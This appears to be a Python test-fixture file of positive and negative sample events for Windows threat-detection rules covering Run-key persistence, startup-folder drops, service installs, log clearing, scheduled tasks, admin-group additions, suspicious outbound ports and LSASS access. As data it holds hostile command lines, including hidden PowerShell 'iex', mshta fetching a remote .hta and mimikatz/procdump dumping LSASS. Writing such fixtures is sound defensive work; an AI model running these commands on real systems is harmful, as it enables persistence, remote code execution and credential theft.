"""Fixture specs: Windows registry / file / service / security / network / process-access rules."""
from ..builders import (CMD, EXPLORER, POWERSHELL, wacc, wfile, wnet, wreg, wsec, wsys)

SID = r"HKU\S-1-5-21-1004336348-1177238915-682003330-1001"
RUN = SID + r"\Software\Microsoft\Windows\CurrentVersion\Run"
STARTUP = r"C:\Users\alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup"
LSASS = r"C:\Windows\System32\lsass.exe"
S32 = r"C:\Windows\System32"

SPECS = {
    "win_reg_run_key_suspicious_value": {
        "pos": [
            wreg(RUN + r"\Updater", r"C:\Users\alice\AppData\Local\Temp\upd.exe", image=POWERSHELL),
            wreg(r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Svc", "powershell.exe -w hidden -c iex (gc C:\\x.ps1)", image=CMD),
            wreg(SID + r"\Software\Microsoft\Windows\CurrentVersion\RunOnce\Boot", "mshta http://198.51.100.9/a.hta", image=S32 + r"\reg.exe"),
            wreg(RUN + r"\Sync", r"wscript.exe C:\Users\Public\a.vbs", image=S32 + r"\reg.exe"),
            wreg(r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" + "\\", r'"c:\windows\tasks\taskhost.exe"', image=r"C:\Users\Public\tools\evasion\a.exe"),
        ],
        "neg": [
            wreg(RUN + r"\RunOnceSetup", r'"C:\Program Files\Foo\setup.exe" /finish', image=S32 + r"\msiexec.exe"),
            wreg(SID + r"\Software\Classes\Applications\x\command", "powershell.exe -File C:\\tools\\x.ps1", image=EXPLORER),
            wreg(RUN + r"\Teams", r'"C:\Program Files (x86)\Teams Installer\Teams.exe" --checkInstall --source=default', image=EXPLORER),
            wreg(RUN + r"\Dropbox", r'"C:\Program Files (x86)\Dropbox\Client\Dropbox.exe" /systemstartup', image=EXPLORER),
            wreg(RUN + r"\Zoom", r"C:\Users\bob\AppData\Roaming\Zoom\bin\Zoom.exe --silent", image=EXPLORER),
        ],
    },
    "win_file_startup_folder_executable_drop": {
        "pos": [
            wfile(STARTUP + r"\update.lnk", image=POWERSHELL),
            wfile(STARTUP + r"\start.bat", image=CMD),
            wfile(STARTUP + r"\helper.vbs", image=S32 + r"\wscript.exe"),
            wfile(STARTUP + r"\inv.exe", image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"),
        ],
        "neg": [
            wfile(STARTUP + r"\OneNote.lnk", image=S32 + r"\msiexec.exe"),
            wfile(STARTUP + r"\desktop.ini", image=EXPLORER),
            wfile(STARTUP + r"\notes.txt", image=r"C:\Windows\System32\notepad.exe"),
            wfile(r"C:\Users\alice\Desktop\update.lnk", image=POWERSHELL),
            wfile(r"C:\Users\alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Accessories\Paint.lnk", image=S32 + r"\msiexec.exe"),
        ],
    },
    "win_sys_service_install_suspicious_binary": {
        "pos": [
            wsys(7045, ServiceName="UpdaterSvc", ImagePath=r"%COMSPEC% /c powershell -nop -w hidden -c iex (gc C:\x.ps1)", StartType="demand start"),
            wsys(7045, ServiceName="svchelper", ImagePath=r"C:\Windows\Temp\svc.exe", StartType="auto start"),
            wsys(7045, ServiceName="PSEXESVC", ImagePath=r"cmd.exe /c echo x > \\.\pipe\y", StartType="demand start"),
            wsys(7045, ServiceName="agent", ImagePath=r"C:\Users\Public\agent.exe", StartType="auto start"),
            wsys(7045, ServiceName="spoolfool", ImagePath="cmd.exe", StartType="auto start", AccountName="LocalSystem"),
        ],
        "neg": [
            wsys(7045, ServiceName="Netsvc", ImagePath=r"C:\Windows\system32\svchost.exe -k netsvcs", StartType="auto start"),
            wsys(7045, ServiceName="VendorAgent", ImagePath=r'"C:\Program Files\Vendor\agent.exe" --service', StartType="auto start"),
            wsys(7036, ServiceName="Helper", State="running", ImagePath=r"C:\Windows\Temp\svc.exe"),
            wsys(7040, ServiceName="BITS", State="demand start", ImagePath=r"C:\Users\Public\x.exe"),
        ],
    },
    "win_sec_audit_log_cleared": {
        "pos": [
            wsec(1102, SubjectUserName="alice", SubjectDomainName="CORP", SubjectLogonId="0x3e7a1"),
            wsec(1102, SubjectUserName="Administrator", SubjectDomainName="SRV-APP-02", SubjectLogonId="0x1f4b2"),
            wsec(1102, SubjectUserName="svc_deploy", SubjectDomainName="CORP", SubjectLogonId="0x8a1c0"),
        ],
        "neg": [
            wsec(1100, Message="The event logging service has shut down"),
            wsec(4624, TargetUserName="alice", LogonType=2),
            wsec(4688, NewProcessName=r"C:\Windows\System32\wevtutil.exe", CommandLine="wevtutil qe Security"),
            wsec(4719, SubjectUserName="SYSTEM", Message="System audit policy was changed"),
        ],
    },
    "win_sec_scheduled_task_created_suspicious": {
        "pos": [
            wsec(4698, TaskName="\\Updater", SubjectUserName="alice",
                 TaskContent="<Task><Actions><Exec><Command>powershell.exe</Command><Arguments>-w hidden -enc SQBFAFgA</Arguments></Exec></Actions></Task>"),
            wsec(4698, TaskName="\\Sync", SubjectUserName="bob",
                 TaskContent="<Task><Actions><Exec><Command>C:\\Users\\Public\\a.exe</Command></Exec></Actions></Task>"),
            wsec(4698, TaskName="\\Maint", SubjectUserName="carol",
                 TaskContent="<Task><Actions><Exec><Command>cmd.exe</Command><Arguments>/c C:\\Windows\\Temp\\x.bat</Arguments></Exec></Actions></Task>"),
            wsec(4698, TaskName="\\Web", SubjectUserName="dave",
                 TaskContent="<Task><Actions><Exec><Command>mshta.exe</Command><Arguments>http://198.51.100.4/a.hta</Arguments></Exec></Actions></Task>"),
        ],
        "neg": [
            wsec(4698, TaskName="\\Backup", SubjectUserName="svc_backup",
                 TaskContent="<Task><Actions><Exec><Command>C:\\Program Files\\Veeam\\backup.exe</Command></Exec></Actions></Task>"),
            wsec(4698, TaskName="\\Cleanup", SubjectUserName="SYSTEM",
                 TaskContent="<Task><Actions><Exec><Command>C:\\Windows\\System32\\cleanmgr.exe</Command></Exec></Actions></Task>"),
            wsec(4699, TaskName="\\Updater", SubjectUserName="alice",
                 TaskContent="<Task><Actions><Exec><Command>powershell.exe</Command></Exec></Actions></Task>"),
            wsec(4702, TaskName="\\Sync", SubjectUserName="bob",
                 TaskContent="<Task><Actions><Exec><Command>cmd.exe</Command></Exec></Actions></Task>"),
        ],
    },
    "win_sec_member_added_to_local_admins": {
        "pos": [
            wsec(4732, TargetUserName="Administrators", SubjectUserName="alice", MemberSid="S-1-5-21-1-2-3-1105"),
            wsec(4732, TargetUserName="Administrators", SubjectUserName="bob", MemberSid="S-1-5-21-1-2-3-1190"),
            wsec(4732, TargetUserName="administrators", SubjectUserName="svc_deploy", MemberSid="S-1-5-21-1-2-3-1210"),
        ],
        "neg": [
            wsec(4732, TargetUserName="Remote Desktop Users", SubjectUserName="helpdesk", MemberSid="S-1-5-21-1-2-3-1105"),
            wsec(4732, TargetUserName="Administrators", SubjectUserName="WS-HR-007$", MemberSid="S-1-5-21-1-2-3-500"),
            wsec(4733, TargetUserName="Administrators", SubjectUserName="alice", MemberSid="S-1-5-21-1-2-3-1105"),
            wsec(4728, TargetUserName="Domain Admins", SubjectUserName="alice", MemberSid="S-1-5-21-1-2-3-1105"),
        ],
    },
    "win_net_lolbin_outbound_suspicious_port": {
        "pos": [
            wnet(POWERSHELL, "203.0.113.50", 4444),
            wnet(S32 + r"\rundll32.exe", "198.51.100.7", 1337),
            wnet(S32 + r"\mshta.exe", "198.51.100.8", 9001),
            wnet(S32 + r"\regsvr32.exe", "192.0.2.44", 4443),
        ],
        "neg": [
            wnet(POWERSHELL, "52.1.1.1", 443),
            wnet(POWERSHELL, "10.20.0.5", 4444),
            wnet(r"C:\Program Files\Google\Chrome\Application\chrome.exe", "203.0.113.9", 5555),
            wnet(CMD, "8.8.8.8", 80),
            wnet(S32 + r"\rundll32.exe", "192.168.5.20", 31337),
        ],
    },
    "win_acc_lsass_suspicious_access": {
        "pos": [
            wacc(r"C:\Users\Public\mimi.exe", LSASS, "0x1010"),
            wacc(r"C:\Windows\Temp\x.exe", LSASS, "0x1fffff"),
            wacc(r"C:\Tools\procdump.exe", LSASS, "0x1fffff"),
            wacc(r"C:\Users\alice\AppData\Local\Temp\d.exe", LSASS, "0x1410"),
            wacc(r"C:\Users\IEUser\Desktop\mimikatz_trunk\Win32\mimikatz.exe", LSASS, "0x00001010"),
            wacc(r"C:\Users\IEUser\Desktop\procdump.exe", LSASS, "0x001fffff"),
        ],
        "neg": [
            wacc(r"C:\Program Files\Windows Defender Advanced Threat Protection\MsSense.exe", LSASS, "0x1410"),
            wacc(S32 + r"\csrss.exe", LSASS, "0x1fffff"),
            wacc(S32 + r"\taskmgr.exe", LSASS, "0x001fffff"),
            wacc(r"C:\Users\Public\tool.exe", LSASS, "0x00001000"),
            wacc(r"C:\Users\Public\tool.exe", LSASS, "0x1000"),
            wacc(r"C:\Users\Public\tool.exe", r"C:\Windows\System32\notepad.exe", "0x1fffff"),
        ],
    },
}
